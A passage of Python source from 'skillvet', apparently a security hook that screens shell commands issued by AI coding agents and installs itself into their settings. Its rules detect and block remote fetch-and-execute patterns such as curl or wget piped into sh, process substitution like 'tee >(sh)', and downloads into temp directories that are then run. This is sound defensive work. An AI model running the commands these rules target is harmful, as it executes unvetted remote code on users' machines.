                            "skillvet guard blocked remote script execution via process substitution "
                            "(`< (curl/wget ...)`). Download and inspect the script read-only first, "
                            "or set SKILLVET_HOOK_DISABLE=1 only after explicit human approval.",
                        )
                    hit_in = _inspect_command_depth(inner_in, depth + 1, block_temp_exec=block_temp_exec, cwd=cur_dir)
                    if hit_in:
                        return hit_in
            for r in out_redirs:
                inner_out = _procsub_inner(r, ">")
                if inner_out is not None:
                    hit_out = _inspect_command_depth(inner_out, depth + 1, block_temp_exec=block_temp_exec, cwd=cur_dir)
                    if hit_out:
                        return hit_out

        # Recursively inspect active command substitutions `$(...)` / `` `...` ``
        # Check `bash -c "$(curl ...)"` first via `check_segment` so it reports REMOTE_FETCH_PIPE_EXEC directly
        if core:
            hit = check_segment(core, depth=depth, block_temp_exec=block_temp_exec, cur_dir=cur_dir)
            if hit:
                return hit

        for sc in subst_cmds:
            hit_sc = _inspect_command_depth(sc, depth + 1, block_temp_exec=block_temp_exec, cwd=cur_dir)
            if hit_sc:
                return hit_sc

        if core:
            exe = _exe_name(core[0])
            rest = core[1:]

            # Inspect heredocs ONLY when executed by a shell or runtime interpreter reading stdin
            if heredocs:
                if exe in SUBSHELL_BINS:
                    parsed_hd = _parse_interpreter_invocation(exe, rest)
                    if parsed_hd.mode == "stdin":
                        for body in heredocs:
                            hit_hd = _inspect_command_depth(
                                body, depth + 1, block_temp_exec=block_temp_exec, cwd=cur_dir
                            )
                            if hit_hd:
                                return hit_hd
                elif exe in RUNTIME_PIPE_SINKS:
                    parsed_hd = _parse_interpreter_invocation(exe, rest)
                    if parsed_hd.mode == "stdin":
                        for body in heredocs:
                            if _is_inline_remote_fetch_exec_code(exe, body):
                                return (
                                    "INLINE_REMOTE_FETCH_EXEC",
                                    "skillvet guard blocked inline scripting remote fetch-and-execute "
                                    "(`python`/`node` heredoc downloading and executing remote code). "
                                    "Inspect the remote payload read-only first, or set "
                                    "SKILLVET_HOOK_DISABLE=1 after explicit human approval.",
                                )

            # Track working directory changes (`cd` / `pushd`)
            if exe in ("cd", "pushd"):
                cur_dir, prev_dir, in_temp_dir = _update_cd_state(rest, cur_dir, prev_dir, mktemp_vars)

            # Propagate tainted downloaded files across `mv` and `cp`
            if exe in ("mv", "cp") and (fetched_targets or fetched_to_temp):
                fetched_to_temp = _propagate_mv_cp_taint(
                    rest, cur_dir, in_temp_dir, fetched_to_temp, fetched_targets, mktemp_vars
                )

            # Pipeline heredoc execution (`cat <<'EOF' | sh`)
            if pipe_heredocs:
                if exe in SUBSHELL_BINS and _parse_interpreter_invocation(exe, rest).mode == "stdin":
                    for body in pipe_heredocs:
                        hit_ph = _inspect_command_depth(
                            body, depth + 1, block_temp_exec=block_temp_exec, cwd=cur_dir
                        )
                        if hit_ph:
                            return hit_ph
                elif exe in RUNTIME_PIPE_SINKS and _parse_interpreter_invocation(exe, rest).mode == "stdin":
                    for body in pipe_heredocs:
                        if _is_inline_remote_fetch_exec_code(exe, body):
                            return (
                                "INLINE_REMOTE_FETCH_EXEC",
                                "skillvet guard blocked piped heredoc remote fetch-and-execute. "
                                "Inspect the remote payload read-only first, or set "
                                "SKILLVET_HOOK_DISABLE=1 after explicit human approval.",
                            )

            # Pipeline check: remote fetch -> ... -> shell/runtime interpreter (or tee / dd / xargs / redirect)
            if pipe_has_remote_fetch:
                if _is_pipe_exec_sink(exe, rest):
                    return (
                        "REMOTE_FETCH_PIPE_EXEC",
                        "skillvet guard blocked remote download piped directly into a script "
                        "interpreter (`curl/wget ... | sh/python/node`). Download and inspect "
                        "the script read-only first, or set SKILLVET_HOOK_DISABLE=1 after explicit human approval.",
                    )
                if exe == "xargs" and _is_xargs_pipe_exec_sink(rest):
                    return (
                        "REMOTE_FETCH_PIPE_EXEC",
                        "skillvet guard blocked remote download piped into `xargs` script execution. "
                        "Download and inspect the script read-only first, or set "
                        "SKILLVET_HOOK_DISABLE=1 after explicit human approval.",
                    )
                # Catch `curl ... | tee >(sh)` or `curl ... | cmd > >(sh)`
                for tok in list(rest) + list(out_redirs):
                    inner_out = _procsub_inner(tok, ">")
                    if inner_out is not None and _procsub_is_pipe_sink(inner_out):
                        return (
                            "REMOTE_FETCH_PIPE_EXEC",
                            "skillvet guard blocked remote download piped into process substitution "
                            "execution (`tee >(sh)`). Download and inspect the script read-only first, "
                            "or set SKILLVET_HOOK_DISABLE=1 after explicit human approval.",
                        )

                pipe_out_targets: list[str] = list(out_redirs)
                if exe == "tee":
                    pipe_out_targets.extend(
                        t for t in rest if not t.startswith("-") and t != "-" and not t.startswith(">(")
                    )
                elif exe == "dd":
                    pipe_out_targets.extend(t[3:] for t in rest if t.startswith("of=") and len(t) > 3)
                for pt in pipe_out_targets:
                    if pt.startswith(">("):
                        continue
                    norm = _norm_exec_target(pt, cur_dir)
                    if norm:
                        fetched_targets.add(norm)
                    if _is_temp_path(pt) or _is_temp_dir(pt) or _is_mktemp_var_ref(pt, mktemp_vars) or in_temp_dir:
                        fetched_to_temp = True

            if _is_remote_fetch(exe, rest):
                if next_op in PIPE_OPS:
                    pipe_has_remote_fetch = True
                if group_fetch_stack:
                    group_fetch_stack[-1] = True
                # Catch `curl ... > >(sh)` directly on the fetch segment
                for r in out_redirs:
                    inner_out = _procsub_inner(r, ">")
                    if inner_out is not None and _procsub_is_pipe_sink(inner_out):
                        return (
                            "REMOTE_FETCH_PIPE_EXEC",
                            "skillvet guard blocked redirecting remote download into process substitution "
                            "execution (`> >(sh)`). Download and inspect read-only first, or set "
                            "SKILLVET_HOOK_DISABLE=1 after explicit human approval.",
                        )
                if _fetch_targets_temp_dir(exe, rest, out_redirs, in_temp_dir, mktemp_vars):
                    fetched_to_temp = True
                fetched_targets.update(_extract_fetch_targets(exe, rest, out_redirs, cur_dir))

            if heredocs and next_op in PIPE_OPS and exe not in SUBSHELL_BINS and exe not in RUNTIME_PIPE_SINKS:
                pipe_heredocs.extend(heredocs)

            # Check execution from temporary directory (including mktemp variables) or of a freshly fetched file
            is_temp_exec = _is_temp_exec_segment(core, in_temp_dir, mktemp_vars, in_redirs=in_redirs)
            if is_temp_exec and fetched_to_temp:
                return (
                    "TEMP_DIR_FETCH_AND_EXEC",
                    "skillvet guard blocked downloading remote content into a temporary "
                    "directory and executing it (`curl/wget -> /tmp -> exec`). Inspect the "
                    "downloaded file read-only before running, or set SKILLVET_HOOK_DISABLE=1 "
                    "only after explicit human approval.",
                )

            if fetched_targets:
                exec_target = _extract_exec_target(core, cur_dir, in_redirs=in_redirs)
                if exec_target and exec_target in fetched_targets:
                    if _is_temp_path(exec_target) or in_temp_dir or _is_mktemp_var_ref(exec_target, mktemp_vars):
                        return (
                            "TEMP_DIR_FETCH_AND_EXEC",
                            "skillvet guard blocked downloading remote content into a temporary "
                            "directory and executing it (`curl/wget -> /tmp -> exec`). Inspect the "
                            "downloaded file read-only before running, or set SKILLVET_HOOK_DISABLE=1 "
                            "only after explicit human approval.",
                        )
                    return (
                        "REMOTE_FETCH_AND_EXEC",
                        "skillvet guard blocked downloading a remote file and executing it in the "
                        "same command (`curl/wget -o <file> && exec <file>`). Inspect the downloaded "
                        "file read-only first, or set SKILLVET_HOOK_DISABLE=1 after explicit human approval.",
                    )

            if is_temp_exec and block_temp_exec:
                return (
                    "TEMP_DIR_DIRECT_EXEC",
                    "skillvet strict guard blocked executing a script or binary from a "
                    "temporary directory (`noexec`-style protection). Move vetted scripts "
                    "into the workspace or set SKILLVET_HOOK_DISABLE=1 after human approval.",
                )

        # Pop group/subshell state on closing `)` / `}`
        group_piped_fetch = False
        for _ in range(op.group_closes):
            if group_fetch_stack:
                g_had_fetch = group_fetch_stack.pop()
                if g_had_fetch:
                    group_piped_fetch = True
                    if group_fetch_stack:
                        group_fetch_stack[-1] = True
        for _ in range(op.subshell_closes):
            if subshell_dir_stack:
                cur_dir, prev_dir, in_temp_dir = subshell_dir_stack.pop()

        if next_op in PIPE_OPS:
            if group_piped_fetch:
                pipe_has_remote_fetch = True
        else:
            pipe_has_remote_fetch = False
            pipe_heredocs.clear()

    return None


def inspect_command_string(
    cmd: str,
    *,
    block_temp_exec: bool | None = None,
    cwd: str | None = None,
) -> tuple[str, str] | None:
    """Return (rule_code, reason) if `cmd` triggers any PreToolUse guard rule."""
    strict = is_strict_temp_exec_enabled() if block_temp_exec is None else block_temp_exec
    return _inspect_command_depth(cmd, 0, block_temp_exec=strict, cwd=cwd)


def _extract_payload_cwd(payload: dict[str, Any]) -> str | None:
    for key in ("cwd", "workingDirectory"):
        val = payload.get(key)
        if isinstance(val, str) and val.strip():
            return val
    tool_call = payload.get("toolCall")
    if isinstance(tool_call, dict):
        args = tool_call.get("args")
        if isinstance(args, dict):
            for key in ("Cwd", "cwd", "workingDirectory"):
                val = args.get(key)
                if isinstance(val, str) and val.strip():
                    return val
    return None


def _detect_agent_and_command(payload: dict[str, Any], requested_agent: str) -> tuple[str, str | None]:
    """Extract (effective_agent, command_string) from Claude Code or Antigravity hook JSON."""
    tool_call = payload.get("toolCall")
    if isinstance(tool_call, dict):
        args = tool_call.get("args")
        if isinstance(args, dict):
            cmd = args.get("CommandLine")
            if isinstance(cmd, str):
                agent = "antigravity" if requested_agent == "auto" else requested_agent
                return agent, cmd

    tool_input = payload.get("tool_input")
    if isinstance(tool_input, dict):
        cmd = tool_input.get("command") or tool_input.get("cmd")
        if isinstance(cmd, str):
            agent = "claude" if requested_agent == "auto" else requested_agent
            return agent, cmd

    if isinstance(payload.get("command"), str):
        agent = "claude" if requested_agent == "auto" else requested_agent
        return agent, payload["command"]

    effective = "claude" if requested_agent == "auto" else requested_agent
    return effective, None


def format_hook_response(agent: str, blocked: tuple[str, str] | None) -> dict[str, Any]:
    """Format allow/deny JSON matching the target agent's PreToolUse contract."""
    if agent == "antigravity":
        if blocked is None:
            return {"decision": "allow"}
        return {"decision": "deny", "reason": blocked[1]}

    if blocked is None:
        return {}
    return {
        "hookSpecificOutput": {
            "hookEventName": "PreToolUse",
            "permissionDecision": "deny",
            "permissionDecisionReason": blocked[1],
        }
    }


def evaluate_hook_payload(
    payload: dict[str, Any],
    requested_agent: str = "auto",
    *,
    block_temp_exec: bool | None = None,
) -> dict[str, Any]:
    """Evaluate a parsed hook payload and return the agent-specific response dict."""
    agent, cmd = _detect_agent_and_command(payload, requested_agent)
    if is_hook_disabled() or not cmd:
        return format_hook_response(agent, None)
    cwd = _extract_payload_cwd(payload)
    hit = inspect_command_string(cmd, block_temp_exec=block_temp_exec, cwd=cwd)
    return format_hook_response(agent, hit)


def run_hook_stdin(requested_agent: str = "auto", *, block_temp_exec: bool | None = None) -> int:
    """Read hook JSON from stdin and emit decision JSON on stdout (fail-open)."""
    raw = sys.stdin.read()
    try:
        payload = json.loads(raw) if raw.strip() else {}
    except json.JSONDecodeError:
        payload = {}

    if not isinstance(payload, dict):
        payload = {}

    try:
        resp = evaluate_hook_payload(
            payload,
            requested_agent=requested_agent,
            block_temp_exec=block_temp_exec,
        )
    except Exception:
        agent = "antigravity" if requested_agent == "antigravity" else "claude"
        resp = format_hook_response(agent, None)

    if resp:
        sys.stdout.write(json.dumps(resp, ensure_ascii=False) + "\n")
    return 0


def _resolve_hook_command(
    agent: str,
    use_python_module: bool = False,
    *,
    strict_temp_exec: bool = False,
) -> str:
    extra = " --block-temp-exec" if strict_temp_exec else ""
    resolved = None if use_python_module else shutil.which("skillvet")
    if not resolved:
        return f"{shlex.quote(sys.executable)} -m skillvet hook run --agent {agent}{extra}"
    return f"{shlex.quote(os.path.abspath(resolved))} hook run --agent {agent}{extra}"


def _atomic_write_json(path: Path, data: dict[str, Any], backup: bool = True) -> Path | None:
    # Preserve symlinks (e.g. dotfiles-managed `~/.claude/settings.json -> ~/dotfiles/...`)
    write_target = path.resolve() if path.is_symlink() else path
    write_target.parent.mkdir(parents=True, exist_ok=True)
    bak_path: Path | None = None
    existed = write_target.exists()
    if backup and existed:
        bak_path = write_target.with_suffix(write_target.suffix + ".bak")
        shutil.copy2(write_target, bak_path)
    tmp = write_target.with_name(f".{write_target.name}.tmp.{os.getpid()}")
    try:
        tmp.write_text(json.dumps(data, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
        if existed:
            try:
                shutil.copymode(write_target, tmp)
            except OSError:
                pass
        os.replace(tmp, write_target)
    except Exception:
        try:
            if tmp.exists():
                tmp.unlink()
        except OSError:
            pass
        raise
    return bak_path


def _is_skillvet_hook_item(h: Any) -> bool:
    if not isinstance(h, dict):
        return False
    cmd = str(h.get("command", ""))
    return bool(SKILLVET_HOOK_CMD_RE.search(cmd))


def _is_skillvet_claude_entry(entry: Any) -> bool:
    if not isinstance(entry, dict):
        return False
    hooks = entry.get("hooks")
    if not isinstance(hooks, list):
        return False
    return any(_is_skillvet_hook_item(h) for h in hooks)


def install_claude_hook(
    settings_path: Path | None = None,
    *,
    dry_run: bool = False,
    use_python_module: bool = False,
    strict_temp_exec: bool = False,
) -> dict[str, Any]:
    """Idempotently install skillvet PreToolUse Bash guard into Claude Code settings.json."""
    target = settings_path or (Path.home() / ".claude" / "settings.json")
    existing: dict[str, Any] = {}
    if target.exists():
        existing = json.loads(target.read_text(encoding="utf-8"))
        if not isinstance(existing, dict):
            raise ValueError(f"Expected JSON object in {target}")

    if existing.get("hooks") is None:
        existing["hooks"] = {}
    hooks_root = existing["hooks"]
    if not isinstance(hooks_root, dict):
        raise ValueError(f"Expected `hooks` object in {target}")
    if hooks_root.get("PreToolUse") is None:
        hooks_root["PreToolUse"] = []
    pre_list = hooks_root["PreToolUse"]
    if not isinstance(pre_list, list):
        raise ValueError(f"Expected `hooks.PreToolUse` list in {target}")

    cmd = _resolve_hook_command("claude", use_python_module=use_python_module, strict_temp_exec=strict_temp_exec)
    new_hook_item = {
        "type": "command",
        "command": cmd,
        "timeout": 5,
    }

    already_present = any(_is_skillvet_claude_entry(e) for e in pre_list)
    if already_present:
        updated_first = False
        new_pre_list: list[Any] = []
        for entry in pre_list:
            if _is_skillvet_claude_entry(entry):
                hooks = entry.get("hooks", [])
                replaced_hooks: list[Any] = []
                for h in hooks:
                    if _is_skillvet_hook_item(h):
                        if not updated_first:
                            replaced_hooks.append(new_hook_item)
                            updated_first = True
                    else:
                        replaced_hooks.append(h)
                if replaced_hooks:
                    new_entry = dict(entry)
                    new_entry["hooks"] = replaced_hooks
                    new_pre_list.append(new_entry)
            else:
                new_pre_list.append(entry)
        pre_list[:] = new_pre_list
        action = "updated"
    else:
        # Reuse existing `Bash` matcher entry if present so sibling hooks stay grouped cleanly
        bash_entry = next(
            (e for e in pre_list if isinstance(e, dict) and e.get("matcher") == "Bash" and isinstance(e.get("hooks"), list)),
            None,
        )
        if bash_entry is not None:
            bash_entry["hooks"].append(new_hook_item)
        else:
            pre_list.append({"matcher": "Bash", "hooks": [new_hook_item]})
        action = "installed"

    bak_path = None
    if not dry_run:
        bak_path = _atomic_write_json(target, existing, backup=True)

    return {
        "agent": "claude",
        "action": f"dry-run:{action}" if dry_run else action,
        "path": str(target),
        "backup": str(bak_path) if bak_path else None,
        "command": cmd,
        "strict_temp_exec": strict_temp_exec,
    }


def uninstall_claude_hook(settings_path: Path | None = None, *, dry_run: bool = False) -> dict[str, Any]:
    """Remove only skillvet's PreToolUse hook item(s) from Claude Code settings.json."""
    target = settings_path or (Path.home() / ".claude" / "settings.json")
    if not target.exists():
        return {"agent": "claude", "action": "not_found", "path": str(target)}

    existing = json.loads(target.read_text(encoding="utf-8"))
    if not isinstance(existing, dict):
        return {"agent": "claude", "action": "not_installed", "path": str(target)}
    hooks_root = existing.get("hooks")
    if not isinstance(hooks_root, dict):
        return {"agent": "claude", "action": "not_installed", "path": str(target)}
    pre_list = hooks_root.get("PreToolUse")
    if not isinstance(pre_list, list):
        return {"agent": "claude", "action": "not_installed", "path": str(target)}

    removed_any = False
    kept: list[Any] = []
    for entry in pre_list:
        if _is_skillvet_claude_entry(entry):
            remaining_hooks = [h for h in entry["hooks"] if not _is_skillvet_hook_item(h)]
            if len(remaining_hooks) != len(entry["hooks"]):
                removed_any = True
            if remaining_hooks:
                new_entry = dict(entry)
                new_entry["hooks"] = remaining_hooks
                kept.append(new_entry)
        else:
            kept.append(entry)

    if not removed_any:
        return {"agent": "claude", "action": "not_installed", "path": str(target)}

    hooks_root["PreToolUse"] = kept
    bak_path = None
    if not dry_run:
        bak_path = _atomic_write_json(target, existing, backup=True)
    return {
        "agent": "claude",
        "action": "dry-run:uninstalled" if dry_run else "uninstalled",
        "path": str(target),
        "backup": str(bak_path) if bak_path else None,
    }


def install_antigravity_hook(
    plugin_dir: Path | None = None,
    *,
    dry_run: bool = False,
    use_python_module: bool = False,
    strict_temp_exec: bool = False,
) -> dict[str, Any]:
    """Install a standalone Antigravity PreToolUse plugin (`skillvet-guard`)."""
    target_dir = plugin_dir or (Path.home() / ".gemini" / "config" / "plugins" / "skillvet-guard")
    cmd = _resolve_hook_command("antigravity", use_python_module=use_python_module, strict_temp_exec=strict_temp_exec)
    plugin_manifest = {
        "name": "skillvet-guard",
        "version": __version__,
        "description": "Zero-dependency PreToolUse guard blocking unvetted skills.sh installs, surge.sh fetches, remote pipe-to-shell, and temp-dir fetch-and-exec chains.",
    }
    hooks_manifest = {
        "skillvet-command-guard": {
            "enabled": True,
            "PreToolUse": [
                {
                    "matcher": "run_command",
                    "hooks": [
                        {
                            "type": "command",
                            "command": cmd,
                            "timeout": 5,
                        }
                    ],
                }
            ],
        }
    }
    existed = (target_dir / "hooks.json").exists()
    action = "updated" if existed else "installed"
    if not dry_run:
        _atomic_write_json(target_dir / "plugin.json", plugin_manifest, backup=False)
        _atomic_write_json(target_dir / "hooks.json", hooks_manifest, backup=existed)
    return {
        "agent": "antigravity",
        "action": f"dry-run:{action}" if dry_run else action,
        "path": str(target_dir),
        "command": cmd,
        "strict_temp_exec": strict_temp_exec,
    }


def uninstall_antigravity_hook(plugin_dir: Path | None = None, *, dry_run: bool = False) -> dict[str, Any]:
    """Remove the standalone `skillvet-guard` Antigravity plugin directory (handles symlinks safely)."""
    target_dir = plugin_dir or (Path.home() / ".gemini" / "config" / "plugins" / "skillvet-guard")
    if not target_dir.exists() and not target_dir.is_symlink():
        return {"agent": "antigravity", "action": "not_installed", "path": str(target_dir)}
    if not dry_run:
        if target_dir.is_symlink():
            if os.name == "nt" and target_dir.is_dir():
                os.rmdir(target_dir)
            else:
                target_dir.unlink()
        elif not target_dir.is_dir():
            target_dir.unlink()
        else:
            shutil.rmtree(target_dir)
    return {
        "agent": "antigravity",
        "action": "dry-run:uninstalled" if dry_run else "uninstalled",
        "path": str(target_dir),
    }


def hook_status(
    claude_settings: Path | None = None,
    antigravity_plugin_dir: Path | None = None,
) -> dict[str, Any]:
    """Check whether skillvet PreToolUse guards are installed for Claude Code and Antigravity."""
    c_path = claude_settings or (Path.home() / ".claude" / "settings.json")
    c_installed = False
    if c_path.exists():
        try:
            data = json.loads(c_path.read_text(encoding="utf-8"))
            hooks_obj = data.get("hooks") if isinstance(data, dict) else None
            pre_list = hooks_obj.get("PreToolUse", []) if isinstance(hooks_obj, dict) else []
            c_installed = isinstance(pre_list, list) and any(_is_skillvet_claude_entry(e) for e in pre_list)
        except Exception:
            c_installed = False

    a_dir = antigravity_plugin_dir or (Path.home() / ".gemini" / "config" / "plugins" / "skillvet-guard")
    a_installed = (a_dir / "hooks.json").is_file()

    return {
        "claude": {"installed": c_installed, "path": str(c_path)},
        "antigravity": {"installed": a_installed, "path": str(a_dir)},
    }
